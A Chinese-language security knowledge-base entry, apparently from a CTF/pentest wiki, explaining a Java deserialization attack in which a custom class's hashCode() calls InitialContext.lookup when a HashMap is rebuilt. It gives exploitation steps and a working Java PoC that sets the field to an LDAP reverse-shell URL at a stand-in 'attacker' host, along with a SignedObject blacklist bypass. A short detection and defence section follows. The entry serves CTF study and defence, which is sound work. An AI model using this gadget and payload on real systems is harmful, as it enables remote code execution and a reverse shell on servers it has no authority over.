---
id: web-java-deser-custom-hashcode-gadget-jndi-lookup
title: 自定义 hashCode 触发 JNDI：HashMap 反序列化重建时调 key.hashCode()，进入类内的 InitialContext.lookup
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: custom-hashcode-gadget-initialcontext-lookup-hashmap-trigger
tags:
- java
- deserialization
- jndi
- hashmap
- hashcode
- custom-gadget
- code-audit
- ldap
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1125
  verified_at: '2026-12-13T06:46:11+08:00'
  notes: 已对照原文与23张图片核对；图01/02 为 hashCode 调 eval 再 new look(name).runcmd 到 InitialContext.lookup，图03 resolveClass 黑名单含 hello/HashMap，图04-07 DNS 出网、LDAP 回连与反弹 shell 读 flag；反射构造 HashMap table 避免本地触发 hashCode 与卡内一致
url: /docs/web/java/deserialization/jndi/web-java-deser-custom-hashcode-gadget-jndi-lookup/
draft: false
kb_aliases:
- hashCode JNDI gadget
- HashMap 触发 hashCode
- 自定义类 hashCode lookup
- 源码 gadget 触发器
- hashCode 调用 eval JNDI
---

## 一句话结论

当业务源码里的可序列化类在 `hashCode()` 中调用 `eval()`/脚本引擎，并最终执行 `new Runner(name).runCMD()` → `InitialContext.lookup(name)` 时，该类本身就是反序列化 gadget：把实例作为键放进 `HashMap`，反序列化 `HashMap.readObject` 重建映射时会调用 `key.hashCode()`，从而用攻击者字段里的 JNDI URL 触发 `lookup`，无需任何第三方 gadget 链。

## 原理

- **HashMap 重建必然调 hashCode**：`HashMap.readObject` 逐条 `putVal(hash(key), key, value, ...)` 恢复映射，`hash(key)` 的第一步就是 `key.hashCode()`。因此反序列化一个含恶意键的 `HashMap` 会执行该键的 `hashCode()`；`HashSet`（内部 HashMap）与 `Hashtable`（`reconstitutionPut` 调 `key.hashCode()`）同理。
- **自定义 hashCode 是 sink 入口**：示例类 `Gadget` 的 `hashCode()` 先调用 `eval()`，`eval()` 执行 `new Runner(this.name).runCMD()`；`Runner.runCMD()` 创建 `InitialContext` 并 `ctx.lookup(this.cmd)`。攻击者控制 `name` 字段即可把 JNDI 地址传进 `lookup`。
- **为什么无需内置链**：传统 JNDI 反序列化链需要一个能把可控字符串送进 `lookup` 的内置类（如 `LdapAttribute`、`BeanFactory`）；本题业务类自己就提供了这条路径，属于"源码自带 gadget"——`hashCode`/`toString`/`equals`/`readObject` 等自动触发方法里的危险调用都可被反序列化容器触发。
- **本地构造的坑**：在生成端把恶意键 `put` 进 HashMap 会立即触发 `hashCode`，导致本地就去 `lookup` 攻击者 URL。可用反射直接构造 `HashMap` 的 `table`/`size`（或在无网络环境构造），使 hashCode 只在目标端反序列化时执行。
- **利用出口**：目标 JDK 较低且允许 LDAP 远程 codebase 时，`InitialContext.lookup(ldap://...)` 拉取远程 Reference/class 执行命令；高版本可改用本地 factory gadget 或其它 JNDI 利用方式。

## 触发条件

- 存在 Java 原生反序列化入口（`ObjectInputStream.readObject` 等），且可控流中可包含 HashMap（或 HashSet/Hashtable）。
- 源码中有可序列化类，其 `hashCode()`（或 `toString()`/`equals()`/`readObject()`）调用了 `eval`、脚本引擎、`InitialContext.lookup`、反射等危险操作，且其中至少一个参数来自可序列化字段。
- classpath 与目标 JNDI 配置允许利用（低 JDK LDAP 远程 codebase，或存在本地 factory gadget）。
- 攻击者可构造对象并序列化；必要时能手工构造 HashMap 内部结构以避免本地触发。

## 利用步骤

1. 审计源码：搜索 `hashCode`/`toString`/`equals`/`readObject` 中的 `eval`、`InitialContext`、`lookup`、`ScriptEngine`、反射调用，定位可控字段与最终 sink。
2. 构造该类的实例，把字段设为 JNDI URL（如 `ldap://attacker:1389/Basic/ReverseShell/...`）。
3. 把实例作为键放进 `HashMap`/`HashSet`/`Hashtable`；生成端用反射构造 `table` 避免 `put` 触发本地 hashCode。
4. 序列化容器并提交到反序列化入口；服务端重建映射时调用 `hashCode` → `eval` → `lookup`，回连 LDAP/HTTP 服务加载远程类执行命令。
5. 若入口有 `resolveClass` 类黑名单，可用 `SignedObject` 二次反序列化包裹内层容器绕过，见变体。

## PoC

```java
// 示例业务类（源码自带 gadget）
class Gadget implements Serializable {
    String name;
    public int hashCode() { eval(); return name == null ? 0 : name.hashCode(); }
    void eval() { try { new Runner(name).runCMD(); } catch (Exception e) { throw new RuntimeException(e); } }
}
class Runner {
    String cmd; Runner(String c) { cmd = c; }
    String runCMD() throws Exception {
        return String.valueOf(new javax.naming.InitialContext().lookup(cmd));
    }
}

// 生成端：反射构造 HashMap，避免 put 时本地触发 hashCode
HashMap<Object,Object> map = new HashMap<>();
setFieldValue(map, "size", 2);
Class<?> nodeC = Class.forName("java.util.HashMap$Node");
Constructor<?> c = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
c.setAccessible(true);
Object[] table = (Object[]) java.lang.reflect.Array.newInstance(nodeC, 2);
Gadget g = new Gadget();
setFieldValue(g, "name", "ldap://attacker:1389/Basic/ReverseShell/attacker/2333");
table[0] = c.newInstance(0, g, g, null);
table[1] = c.newInstance(0, g, g, null);
setFieldValue(map, "table", table);
System.out.println(Base64.getEncoder().encodeToString(serialize(map)));
```

## 变体与关联

- **其它容器触发**：`HashSet` 内部同样用 HashMap；`Hashtable.reconstitutionPut` 调 `key.hashCode()`；`TreeMap` 走 `compareTo` 而非 hashCode。触发方法还可能是 `toString`（被 `String.valueOf`/日志调用）、`equals`（`AbstractMap.equals`）等。
- **绕过 resolveClass 黑名单**：把内层 HashMap 放进 `SignedObject`，用 POJONode/BAVA/EventListenerList 触发 `getObject()` 的普通反序列化，见 [[web-java-deserialization-jackson-signedobject-getobject-short-chain]]。
- **内置 hashCode→JNDI 链**：HashMap→TreeMap/BeanComparator→LdapAttribute→LDAP JNDI，见 [[web-java-deser-jdk14-hashmap-treemap-beancomparator-ldapattribute-jndi]]。
- **高版本 JNDI**：远程 codebase 被禁时改用本地 BeanFactory/EL/H2 INIT 等 factory，见 [[web-java-deserialization-jndi-high-version-beanfactory-el]] 等。
- **边界**：若目标重写了 `readObject` 且不调用 `putVal`、或容器被全局 `ObjectInputFilter` 拦截，触发不成立；业务类若在 `hashCode` 里做了空值/异常保护，需按实际字段与调用链调整。

## 检测与防御

- 禁止在 `hashCode`/`equals`/`toString`/`readObject` 中执行 `eval`、JNDI 查询、脚本引擎、反射等有副作用或可被外部控制的操作；这些方法应是纯函数。
- JNDI 禁止使用不可信名称；关闭 LDAP/RMI 远程 codebase（`com.sun.jndi.ldap.object.trustURLCodebase=false`），并升级 JDK。
- 反序列化使用全局 `ObjectInputFilter` 白名单，而非仅 `resolveClass` 黑名单；禁止不必要的 `HashMap` 等容器携带业务对象。
- 检测：源码审计中出现 `hashCode` 调 `InitialContext.lookup`/`eval` 的模式；反序列化流量中出现自定义业务类与 `HashMap`/`HashSet` 嵌套、随后对未知 LDAP/RMI 地址的连接。
